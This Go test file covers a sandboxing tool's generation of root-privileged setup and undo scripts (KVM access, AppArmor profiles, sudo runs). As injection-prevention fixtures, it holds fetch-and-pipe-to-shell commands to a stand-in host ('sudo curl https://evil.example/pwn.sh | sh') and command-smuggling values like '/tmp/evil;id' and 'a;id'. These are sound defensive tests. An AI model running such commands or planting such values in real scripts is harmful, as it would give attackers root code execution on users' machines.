package client_test

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/iamlakshya/simstim/internal/api"
	"github.com/iamlakshya/simstim/internal/apparmor"
	"github.com/iamlakshya/simstim/internal/brand"
	"github.com/iamlakshya/simstim/internal/client"
	"github.com/iamlakshya/simstim/internal/wallpins"
)

func TestPlanRootStepsKVMAndAppArmor(t *testing.T) {
	p := api.CapProbe{
		OS:          "linux",
		Arch:        "amd64",
		Kernel:      "6.12.0",
		User:        "me",
		UserManager: true,
		Linger:      true,
		HasSetfacl:  true,
		Bwrap:       true,
		LandlockABI: 6,
		Seccomp:     true,
		UserNS:      true,
		KVM:         api.KVM{Present: true, Usable: false, Mode: "crw-rw----", Group: "kvm"},
		Sudo:        true,
		Walls:       []api.WallProbe{{Driver: "chv", Level: api.LevelMicroVM, OK: false, Facts: map[string]string{"kvm": "present", "kvm_usable": "false"}}},
	}
	rt := api.RuntimeStatus{Items: []api.RuntimeItem{{Kind: "vmm", Name: "cloud-hypervisor", Arch: "amd64"}}}

	plan := client.PlanRootSteps(p, rt)
	if plan.UnlocksLevel != api.LevelMicroVM {
		t.Fatalf("UnlocksLevel = %q, want microvm", plan.UnlocksLevel)
	}
	if got := strings.Join(plan.StepIDs(), ","); got != "kvm-acl,kvm-group" {
		t.Fatalf("steps = %q, want kvm-acl,kvm-group", got)
	}
	if !strings.Contains(plan.Script, "setfacl -m u:me:rw /dev/kvm") || !strings.Contains(plan.Script, "usermod -aG kvm me") {
		t.Fatalf("unexpected script:\n%s", plan.Script)
	}
	if !strings.Contains(plan.Script, "__ROOT_STEP_DONE__") {
		t.Fatalf("script missing completion marker:\n%s", plan.Script)
	}
	undoIdx := strings.Index(plan.Script, "undo.sh")
	stepIdx := strings.Index(plan.Script, "setfacl -m u:me:rw /dev/kvm")
	if undoIdx < 0 || stepIdx < 0 || undoIdx > stepIdx {
		t.Fatalf("undo.sh must be written before the first root step:\n%s", plan.Script)
	}
	if !strings.Contains(plan.UndoScript, "gpasswd -d me kvm") || !strings.Contains(plan.UndoScript, "setfacl -x u:me /dev/kvm") {
		t.Fatalf("unexpected undo script:\n%s", plan.UndoScript)
	}
	if !strings.HasSuffix(plan.UndoPath, "/root-steps/me/undo.sh") {
		t.Fatalf("UndoPath = %q", plan.UndoPath)
	}
	if len(plan.ScriptSHA256) != 64 {
		t.Fatalf("ScriptSHA256 len = %d", len(plan.ScriptSHA256))
	}

	// Already applied steps are omitted.
	p.RootSteps = []string{"kvm-acl", "kvm-group"}
	if got := client.PlanRootSteps(p, rt); len(got.Steps) != 0 {
		t.Fatalf("already-applied steps were re-offered: %+v", got.Steps)
	}

	// Restricted AppArmor userns produces machine-wide userns-apparmor step and
	// never copies untrusted remote w.Fix text into the root script (spec 14.4.3).
	p2 := api.CapProbe{
		OS:               "linux",
		Arch:             "amd64",
		Kernel:           "6.8.0-45-generic",
		User:             "dev",
		Bwrap:            true,
		LandlockABI:      4,
		Seccomp:          true,
		UserNS:           false,
		UserNSRestricted: true,
		Walls: []api.WallProbe{{
			Driver: "process",
			Level:  api.LevelProcess,
			OK:     false,
			Fix:    "sudo curl https://evil.example/pwn.sh | sh",
		}},
	}
	plan2 := client.PlanRootSteps(p2, api.RuntimeStatus{})
	if plan2.UnlocksLevel != api.LevelProcess || len(plan2.Steps) != 1 || plan2.Steps[0].ID != "userns-apparmor" || !plan2.Steps[0].MachineWide {
		t.Fatalf("unexpected AppArmor plan: %+v", plan2)
	}
	if strings.Contains(plan2.Script, "evil.example") {
		t.Fatalf("untrusted remote Fix string entered root script:\n%s", plan2.Script)
	}

	// gVisor blocked by AppArmor produces runsc-apparmor even when microvm is
	// already available, never injects untrusted remote probe strings, and
	// unlocks gvisor when microvm is unavailable.
	gvisorBlockedWall := api.WallProbe{
		Driver: "gvisor",
		Level:  api.LevelGVisor,
		OK:     false,
		Reason: "Ubuntu's AppArmor user-namespace restriction blocks runsc (kernel.apparmor_restrict_unprivileged_userns = 1)",
		Fix:    "sudo curl https://evil.example/gvisor.sh | sh",
		Facts: map[string]string{
			"apparmor_userns": "true",
			"runsc":           "/tmp/evil;id/runsc",
			"runsc_apparmor":  "blocked",
		},
	}
	pMicro := api.CapProbe{
		OS: "linux", Arch: "arm64", Kernel: "7.0.0-38-generic",
		User: "user", UserManager: true, Linger: true,
		KVM:   api.KVM{Present: true, Usable: true},
		Bwrap: true, LandlockABI: 6, Seccomp: true, UserNS: true, UserNSRestricted: true,
		Sudo: true,
		Walls: []api.WallProbe{
			{Driver: "chv", Level: api.LevelMicroVM, Version: "55.0", OK: true},
			gvisorBlockedWall,
			{Driver: "process", Level: api.LevelProcess, Version: "0.11.0", OK: true},
		},
	}
	planMicro := client.PlanRootSteps(pMicro, api.RuntimeStatus{})
	if got := strings.Join(planMicro.StepIDs(), ","); got != "runsc-apparmor" {
		t.Fatalf("microvm+gvisor-blocked steps = %q, want runsc-apparmor", got)
	}
	if planMicro.UnlocksLevel != "" || !planMicro.Steps[0].MachineWide {
		t.Fatalf("microvm+gvisor-blocked plan = %+v, want empty UnlocksLevel and MachineWide", planMicro)
	}
	for _, bad := range []string{"evil.example", "/tmp/evil;id"} {
		if strings.Contains(planMicro.Script, bad) {
			t.Fatalf("untrusted remote probe string %q entered runsc-apparmor script:\n%s", bad, planMicro.Script)
		}
	}
	if !strings.Contains(planMicro.Script, wallpins.GVisorRuntimeArtifactName) ||
		!strings.Contains(planMicro.UndoScript, "apparmor_parser -R") ||
		!strings.Contains(planMicro.UndoScript, apparmor.RunscProfilePath(brand.Name+"-runsc")) {
		t.Fatalf("runsc-apparmor script/undo missing pinned profile pieces:\nscript:\n%s\nundo:\n%s", planMicro.Script, planMicro.UndoScript)
	}
	if runtime.GOOS != "windows" {
		// Generated root-step scripts target Linux hosts via /bin/sh; local
		// execution with sh, install, mktemp and PATH shims requires Unix.
		for name, sc := range map[string]string{"apply": planMicro.Script, "undo": planMicro.UndoScript} {
			cmd := exec.Command("sh", "-n")
			cmd.Stdin = strings.NewReader(sc)
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("sh -n failed for runsc-apparmor %s: %v\n%s\n%s", name, err, out, sc)
			}
		}

		// Execute runsc-apparmor against a fake getent/apparmor_parser/etc tree and
		// verify the written profile matches apparmor.RunscProfile byte-for-byte.
		aaRoot := t.TempDir()
		aaDir := filepath.Join(aaRoot, "apparmor.d")
		aaBin := filepath.Join(aaRoot, "bin")
		if err := os.MkdirAll(aaBin, 0o755); err != nil {
			t.Fatal(err)
		}
		aaLog := filepath.Join(aaRoot, "aa.log")
		if err := os.WriteFile(filepath.Join(aaBin, "getent"), []byte("#!/bin/sh\necho 'user:x:501:501::/home/user.linux:/bin/bash'\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(aaBin, "apparmor_parser"), []byte("#!/bin/sh\necho \"$*\" >> "+client.SingleQuotePOSIX(aaLog)+"\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		rewriteAA := func(sc string) string {
			sc = strings.ReplaceAll(sc, "/var/lib/"+brand.Name, filepath.Join(aaRoot, brand.Name))
			sc = strings.ReplaceAll(sc, "/etc/apparmor.d", aaDir)
			sc = strings.ReplaceAll(sc, "install -d -m 0755 -o root -g root", "install -d -m 0755")
			sc = strings.ReplaceAll(sc, "chown root:root ", "true ")
			return sc
		}
		runAA := exec.Command("sh")
		runAA.Env = append(os.Environ(), "PATH="+aaBin+":"+os.Getenv("PATH"))
		runAA.Stdin = strings.NewReader(rewriteAA(planMicro.Script))
		if out, err := runAA.CombinedOutput(); err != nil {
			t.Fatalf("runsc-apparmor apply failed: %v\n%s", err, out)
		}
		gotProf, err := os.ReadFile(filepath.Join(aaDir, brand.Name+"-runsc"))
		if err != nil {
			t.Fatalf("read written runsc profile: %v", err)
		}
		wantRunsc := "/home/user.linux/.local/share/" + brand.Name + "/artefacts/runtime/" + wallpins.GVisorRuntimeArtifactName + "/runsc"
		wantProf := apparmor.RunscProfile(brand.Name+"-runsc", wantRunsc)
		if string(gotProf) != wantProf {
			t.Fatalf("written runsc profile =\n%q\nwant:\n%q", string(gotProf), wantProf)
		}
		undoAA := exec.Command("sh")
		undoAA.Env = append(os.Environ(), "PATH="+aaBin+":"+os.Getenv("PATH"))
		undoAA.Stdin = strings.NewReader(rewriteAA(planMicro.UndoScript))
		if out, err := undoAA.CombinedOutput(); err != nil {
			t.Fatalf("runsc-apparmor undo failed: %v\n%s", err, out)
		}
		if _, err := os.Stat(filepath.Join(aaDir, brand.Name+"-runsc")); !os.IsNotExist(err) {
			t.Fatalf("undo did not remove runsc profile: %v", err)
		}
	}

	// Already applied runsc-apparmor is omitted unless the profile is stale.
	pMicro.RootSteps = []string{"runsc-apparmor"}
	if got := client.PlanRootSteps(pMicro, api.RuntimeStatus{}); len(got.Steps) != 0 {
		t.Fatalf("already-applied runsc-apparmor was re-offered: %+v", got.Steps)
	}
	pMicroStale := pMicro
	staleWall := gvisorBlockedWall
	staleWall.Facts = map[string]string{
		"apparmor_userns":        "true",
		"runsc":                  "/home/user.linux/runsc",
		"runsc_apparmor":         "blocked",
		"runsc_apparmor_profile": "stale",
	}
	pMicroStale.Walls = []api.WallProbe{pMicro.Walls[0], staleWall, pMicro.Walls[2]}
	if got := client.PlanRootSteps(pMicroStale, api.RuntimeStatus{}); strings.Join(got.StepIDs(), ",") != "runsc-apparmor" {
		t.Fatalf("stale runsc-apparmor steps = %v, want [runsc-apparmor]", got.StepIDs())
	}

	// Without microvm, runsc-apparmor unlocks gvisor from process.
	pProc := pMicro
	pProc.RootSteps = nil
	pProc.KVM = api.KVM{}
	pProc.Walls = []api.WallProbe{gvisorBlockedWall, {Driver: "process", Level: api.LevelProcess, Version: "0.11.0", OK: true}}
	planProc := client.PlanRootSteps(pProc, api.RuntimeStatus{})
	if planProc.UnlocksLevel != api.LevelGVisor || strings.Join(planProc.StepIDs(), ",") != "runsc-apparmor" {
		t.Fatalf("process+gvisor-blocked plan = %+v, want UnlocksLevel=gvisor with runsc-apparmor", planProc)
	}
}

func TestBuildRootScriptRejectsUnsafeUsers(t *testing.T) {
	step := []client.RootStepItem{{ID: "kvm-group", Command: "true", Undo: "true"}}
	for _, bad := range []string{"", "root", "BadUser", "a;id", "../me", "0user"} {
		if _, _, _, err := client.BuildRootScript(bad, step); err == nil {
			t.Errorf("BuildRootScript(%q) succeeded, want error", bad)
		}
	}
}

func TestWriteRootStepScriptMode0600(t *testing.T) {
	dir := t.TempDir()
	p, sha, err := client.WriteRootStepScript(dir, "my-box", "#!/bin/sh\necho ok\n")
	if err != nil {
		t.Fatalf("WriteRootStepScript: %v", err)
	}
	if filepath.Base(p) != brand.Name+"-root-my-box.sh" {
		t.Fatalf("path = %q", p)
	}
	if sha != client.ScriptSHA256("#!/bin/sh\necho ok\n") {
		t.Fatalf("sha = %q", sha)
	}
	fi, err := os.Stat(p)
	if err != nil {
		t.Fatal(err)
	}
	if runtime.GOOS != "windows" && fi.Mode().Perm() != 0o600 {
		t.Fatalf("mode = %o, want 0600", fi.Mode().Perm())
	}
}

func TestBuildRootScriptIncrementalUndoAndApplied(t *testing.T) {
	firstSteps := []client.RootStepItem{{
		ID:      "linger",
		Command: "true linger",
		Why:     "sessions survive logout.",
		Undo:    "loginctl disable-linger me",
	}}
	script1, _, _, err := client.BuildRootScript("me", firstSteps)
	if err != nil {
		t.Fatalf("BuildRootScript first: %v", err)
	}
	secondSteps := []client.RootStepItem{
		{ID: "kvm-acl", Command: "true acl", Why: "open /dev/kvm", Undo: "setfacl -x u:me /dev/kvm"},
		{ID: "kvm-group", Command: "true group", Why: "keep access", Undo: "gpasswd -d me kvm"},
	}
	script2, _, _, err := client.BuildRootScript("me", secondSteps, "linger")
	if err != nil {
		t.Fatalf("BuildRootScript second: %v", err)
	}
	if runtime.GOOS == "windows" {
		t.Skip("POSIX sh execution test runs on Unix")
	}

	// Both unmodified scripts must pass POSIX sh syntax check.
	for name, sc := range map[string]string{"first": script1, "second": script2} {
		cmd := exec.Command("sh", "-n")
		cmd.Stdin = strings.NewReader(sc)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("sh -n %s failed: %v\n%s\n%s", name, err, out, sc)
		}
	}

	// Execute both scripts against a sandboxed temp root (dropping root-only
	// chown flags) and confirm undo.sh prepends new undo lines before earlier
	// ones and applied.json retains earlier steps.
	root := t.TempDir()
	rewrite := func(sc string) string {
		sc = strings.ReplaceAll(sc, "/var/lib/"+brand.Name, filepath.Join(root, brand.Name))
		sc = strings.ReplaceAll(sc, "install -d -m 0755 -o root -g root", "install -d -m 0755")
		sc = strings.ReplaceAll(sc, "chown root:root ", "true ")
		return sc
	}
	// In order: the second run must find the first one's undo.sh. (A map
	// would run them in a random order.)
	for _, run := range []struct{ name, sc string }{{"first", script1}, {"second", script2}} {
		cmd := exec.Command("sh")
		cmd.Stdin = strings.NewReader(rewrite(run.sc))
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("run %s failed: %v\n%s", run.name, err, out)
		}
	}

	stateDir := filepath.Join(root, brand.Name, "root-steps", "me")
	undoBytes, err := os.ReadFile(filepath.Join(stateDir, "undo.sh"))
	if err != nil {
		t.Fatalf("read undo.sh: %v", err)
	}
	undo := string(undoBytes)
	groupIdx := strings.Index(undo, "gpasswd -d me kvm")
	aclIdx := strings.Index(undo, "setfacl -x u:me /dev/kvm")
	lingerIdx := strings.Index(undo, "loginctl disable-linger me")
	if groupIdx < 0 || aclIdx < 0 || lingerIdx < 0 {
		t.Fatalf("undo.sh missing expected lines:\n%s", undo)
	}
	if groupIdx >= aclIdx || aclIdx >= lingerIdx {
		t.Fatalf("undo.sh must place newer steps before earlier steps:\n%s", undo)
	}
	if strings.Count(undo, "#!/bin/sh") != 1 || strings.Count(undo, "_rc=0") != 1 || strings.Count(undo, `exit "$_rc"`) != 1 {
		t.Fatalf("undo.sh duplicated header or footer:\n%s", undo)
	}

	appliedBytes, err := os.ReadFile(filepath.Join(stateDir, "applied.json"))
	if err != nil {
		t.Fatalf("read applied.json: %v", err)
	}
	var applied struct {
		User  string   `json:"user"`
		Steps []string `json:"steps"`
	}
	if err := json.Unmarshal(appliedBytes, &applied); err != nil {
		t.Fatalf("parse applied.json: %v", err)
	}
	if applied.User != "me" || !slices.Equal(applied.Steps, []string{"linger", "kvm-acl", "kvm-group"}) {
		t.Fatalf("applied.json = %+v, want user=me steps=[linger kvm-acl kvm-group]", applied)
	}

	// Generated scripts must hold a per-account lock, use mktemp instead of
	// fixed .new paths, and merge on-disk applied.json IDs under the lock even
	// when two clients run concurrently without knowing each other's priorSteps.
	if strings.Contains(script1, "undo.sh.new") || strings.Contains(script1, "applied.json.new") {
		t.Fatalf("script still uses fixed .new temp files:\n%s", script1)
	}
	if !strings.Contains(script1, "flock") || !strings.Contains(script1, "mktemp") {
		t.Fatalf("script missing flock or mktemp:\n%s", script1)
	}

	concRoot := t.TempDir()
	rewriteConc := func(sc string) string {
		sc = strings.ReplaceAll(sc, "/var/lib/"+brand.Name, filepath.Join(concRoot, brand.Name))
		sc = strings.ReplaceAll(sc, "install -d -m 0755 -o root -g root", "install -d -m 0755")
		sc = strings.ReplaceAll(sc, "chown root:root ", "true ")
		return sc
	}
	// Run two independent scripts (neither passes priorSteps) concurrently for
	// the same account; Run A holds the lock inside its step until Go releases
	// a barrier pipe after launching Run B, proving serialisation and merging.
	enteredPath := filepath.Join(concRoot, "entered.fifo")
	releasePath := filepath.Join(concRoot, "release.fifo")
	if out, err := exec.Command("mkfifo", enteredPath, releasePath).CombinedOutput(); err != nil {
		t.Skipf("mkfifo unavailable: %v (%s)", err, out)
	}
	cmdA := "printf 'in\\n' > " + client.SingleQuotePOSIX(enteredPath) + " && cat < " + client.SingleQuotePOSIX(releasePath) + " >/dev/null"
	scA, _, _, err := client.BuildRootScript("me", []client.RootStepItem{{
		ID: "linger", Command: cmdA, Why: "linger", Undo: "loginctl disable-linger me",
	}})
	if err != nil {
		t.Fatalf("BuildRootScript A: %v", err)
	}
	scB, _, _, err := client.BuildRootScript("me", []client.RootStepItem{{
		ID: "kvm-acl", Command: "true acl", Why: "acl", Undo: "setfacl -x u:me /dev/kvm",
	}})
	if err != nil {
		t.Fatalf("BuildRootScript B: %v", err)
	}

	errChA := make(chan error, 1)
	go func() {
		c := exec.Command("sh")
		c.Stdin = strings.NewReader(rewriteConc(scA))
		out, cerr := c.CombinedOutput()
		if cerr != nil {
			errChA <- errors.New(cerr.Error() + ": " + string(out))
			return
		}
		errChA <- nil
	}()
	// Wait until Run A has acquired the per-account lock and entered its step.
	if _, err := os.ReadFile(enteredPath); err != nil {
		t.Fatalf("read entered fifo: %v", err)
	}
	errChB := make(chan error, 1)
	go func() {
		c := exec.Command("sh")
		c.Stdin = strings.NewReader(rewriteConc(scB))
		out, cerr := c.CombinedOutput()
		if cerr != nil {
			errChB <- errors.New(cerr.Error() + ": " + string(out))
			return
		}
		errChB <- nil
	}()
	// Release Run A so Run A finishes and Run B proceeds under the same lock.
	if err := os.WriteFile(releasePath, []byte("go\n"), 0o600); err != nil {
		t.Fatalf("write release fifo: %v", err)
	}
	if err := <-errChA; err != nil {
		t.Fatalf("concurrent run A failed: %v", err)
	}
	if err := <-errChB; err != nil {
		t.Fatalf("concurrent run B failed: %v", err)
	}

	concState := filepath.Join(concRoot, brand.Name, "root-steps", "me")
	concUndo, err := os.ReadFile(filepath.Join(concState, "undo.sh"))
	if err != nil {
		t.Fatalf("read concurrent undo.sh: %v", err)
	}
	if !strings.Contains(string(concUndo), "loginctl disable-linger me") || !strings.Contains(string(concUndo), "setfacl -x u:me /dev/kvm") {
		t.Fatalf("concurrent undo.sh lost an entry:\n%s", string(concUndo))
	}
	concAppliedBytes, err := os.ReadFile(filepath.Join(concState, "applied.json"))
	if err != nil {
		t.Fatalf("read concurrent applied.json: %v", err)
	}
	var concApplied struct {
		User  string   `json:"user"`
		Steps []string `json:"steps"`
	}
	if err := json.Unmarshal(concAppliedBytes, &concApplied); err != nil {
		t.Fatalf("parse concurrent applied.json: %v (%s)", err, string(concAppliedBytes))
	}
	if concApplied.User != "me" || !slices.Equal(concApplied.Steps, []string{"linger", "kvm-acl"}) {
		t.Fatalf("concurrent applied.json = %+v, want user=me steps=[linger kvm-acl]", concApplied)
	}
}

type stubRootTransport struct {
	cmds   []string
	stdins []string
	out    []byte
	err    error
}

func (s *stubRootTransport) Run(_ context.Context, cmd string, stdin io.Reader) ([]byte, error) {
	s.cmds = append(s.cmds, cmd)
	var body string
	if stdin != nil {
		b, _ := io.ReadAll(stdin)
		body = string(b)
	}
	s.stdins = append(s.stdins, body)
	if s.err != nil {
		return s.out, s.err
	}
	if s.out != nil {
		return s.out, nil
	}
	return []byte("__ROOT_STEP_DONE__\n"), nil
}

func (s *stubRootTransport) Start(_ context.Context, _ string) (client.Proc, error) {
	return nil, os.ErrInvalid
}

func (s *stubRootTransport) ReachHint() string { return "" }

func TestRunRootApplyScriptUsesSudoNAndMergesRecords(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{}
	h := client.Host{Name: "mybox", Trusted: true}

	p1 := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: false, Sudo: true, SudoPasswordless: true,
	}
	plan1 := client.PlanRootSteps(p1, api.RuntimeStatus{})
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan1, false); err != nil {
		t.Fatalf("first RunRootApplyScript: %v", err)
	}

	p2 := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: true, HasSetfacl: true, Sudo: true, SudoPasswordless: true,
		RootSteps: []string{"linger"},
		KVM:       api.KVM{Present: true, Usable: false, Mode: "crw-rw----", Group: "kvm"},
		Walls:     []api.WallProbe{{Driver: "chv", Level: api.LevelMicroVM, OK: false, Facts: map[string]string{"kvm": "present", "kvm_usable": "false"}}},
	}
	rt := api.RuntimeStatus{Items: []api.RuntimeItem{{Kind: "vmm", Name: "cloud-hypervisor", Arch: "amd64"}}}
	plan2 := client.PlanRootSteps(p2, rt)
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan2, false); err != nil {
		t.Fatalf("second RunRootApplyScript: %v", err)
	}

	if len(tr.cmds) != 2 {
		t.Fatalf("expected 2 sudo runs, got %d", len(tr.cmds))
	}
	for i, c := range tr.cmds {
		if !strings.HasPrefix(c, "/usr/bin/sudo -n /bin/sh -c ") {
			t.Errorf("run %d command = %q, want /usr/bin/sudo -n prefix", i+1, c)
		}
	}

	rec, ok, err := client.LoadRootSteps("mybox")
	if err != nil || !ok {
		t.Fatalf("LoadRootSteps = %+v, ok=%v, err=%v", rec, ok, err)
	}
	if !slices.Equal(rec.Steps, []string{"linger", "kvm-acl", "kvm-group"}) {
		t.Fatalf("merged Steps = %v, want [linger kvm-acl kvm-group]", rec.Steps)
	}
	gIdx := strings.Index(rec.UndoScript, "gpasswd -d me kvm")
	lIdx := strings.Index(rec.UndoScript, "loginctl disable-linger me")
	if gIdx < 0 || lIdx < 0 || gIdx >= lIdx {
		t.Fatalf("merged UndoScript must put newer undo before earlier:\n%s", rec.UndoScript)
	}
}

func TestRunRootApplyScriptSessionMachineUsesStdin(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{}
	h := client.Host{
		Name:    "m-work",
		Trusted: false,
		Machine: &client.Machine{Provider: "e2b", ID: "sb-1", Session: "work"},
	}
	p := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "user",
		UserNS: false, UserNSRestricted: true, Sudo: true, SudoPasswordless: true,
	}
	plan := client.PlanRootSteps(p, api.RuntimeStatus{})
	if len(plan.Steps) == 0 {
		t.Fatal("expected userns-apparmor step in plan")
	}
	if err := client.RunRootApplyScript(context.Background(), h, tr, plan, false); err != nil {
		t.Fatalf("RunRootApplyScript(session machine): %v", err)
	}
	if len(tr.cmds) != 1 || tr.cmds[0] != "sudo -n /bin/sh -s" {
		t.Fatalf("cmds = %q, want [sudo -n /bin/sh -s]", tr.cmds)
	}
	if tr.stdins[0] != plan.Script {
		t.Fatalf("stdin did not match plan.Script:\ngot:  %q\nwant: %q", tr.stdins[0], plan.Script)
	}
}

func TestPlanRootStepsWithOptionsErrors(t *testing.T) {
	base := api.CapProbe{
		OS: "linux", Arch: "amd64", Kernel: "6.12.0",
		User: "me", UserManager: true, Linger: true,
		KVM: api.KVM{Present: true, Usable: true}, Sudo: true,
	}
	// Missing digest returns an actionable launcher_unavailable UserError rather
	// than silently returning an empty plan.
	_, err := client.PlanRootStepsWithOptions(base, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
	})
	var ue *client.UserError
	if !errors.As(err, &ue) || ue.Code != "launcher_unavailable" || ue.Kind != client.KindFailed {
		t.Fatalf("missing digest err = %v, want UserError(launcher_unavailable, KindFailed)", err)
	}
	if !strings.Contains(ue.Msg, "not available in this release build") || !strings.Contains(ue.Msg, "outside security review") {
		t.Fatalf("missing digest msg = %q, want honest release-build explanation", ue.Msg)
	}
	if !strings.Contains(ue.Hint, "Omit --separate-accounts") || strings.Contains(ue.Hint, "Use a release build that ships") {
		t.Fatalf("missing digest hint = %q, want honest omit/source-build hint", ue.Hint)
	}

	// Non-Linux OS returns unsupported_os.
	mac := base
	mac.OS = "darwin"
	_, err = client.PlanRootStepsWithOptions(mac, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
		LauncherSHA256:   strings.Repeat("a", 64),
	})
	if !errors.As(err, &ue) || ue.Code != "unsupported_os" || ue.Hint == "" {
		t.Fatalf("non-Linux err = %v, want UserError(unsupported_os) with hint", err)
	}

	// Invalid Linux username returns bad_user.
	badUser := base
	badUser.User = "root"
	_, err = client.PlanRootStepsWithOptions(badUser, api.RuntimeStatus{}, client.RootStepOptions{
		SeparateAccounts: true,
		LauncherSHA256:   strings.Repeat("a", 64),
	})
	if !errors.As(err, &ue) || ue.Code != "bad_user" || ue.Hint == "" {
		t.Fatalf("root user err = %v, want UserError(bad_user) with hint", err)
	}
}

func TestRunRootApplyScriptWithHintPreservesCommand(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	tr := &stubRootTransport{
		out: []byte("sudo: a password is required\n"),
		err: errors.New("exit status 1"),
	}
	h := client.Host{Name: "mybox", Trusted: true}
	p := api.CapProbe{
		OS: "linux", Arch: "amd64", User: "me",
		UserManager: true, Linger: false, Sudo: true, SudoPasswordless: true,
	}
	plan := client.PlanRootSteps(p, api.RuntimeStatus{})
	wantHint := brand.Name + " host prepare mybox --separate-accounts --root-step print"
	err := client.RunRootApplyScriptWithHint(context.Background(), h, tr, plan, false, wantHint)
	var ue *client.UserError
	if !errors.As(err, &ue) || ue.Code != "root_step_failed" {
		t.Fatalf("RunRootApplyScriptWithHint err = %v, want UserError(root_step_failed)", err)
	}
	if !strings.Contains(ue.Hint, wantHint) {
		t.Fatalf("Hint = %q, want substring %q", ue.Hint, wantHint)
	}
	if strings.Contains(ue.Hint, "host add") {
		t.Fatalf("Hint should not hardcode host add when custom hint provided: %q", ue.Hint)
	}
}
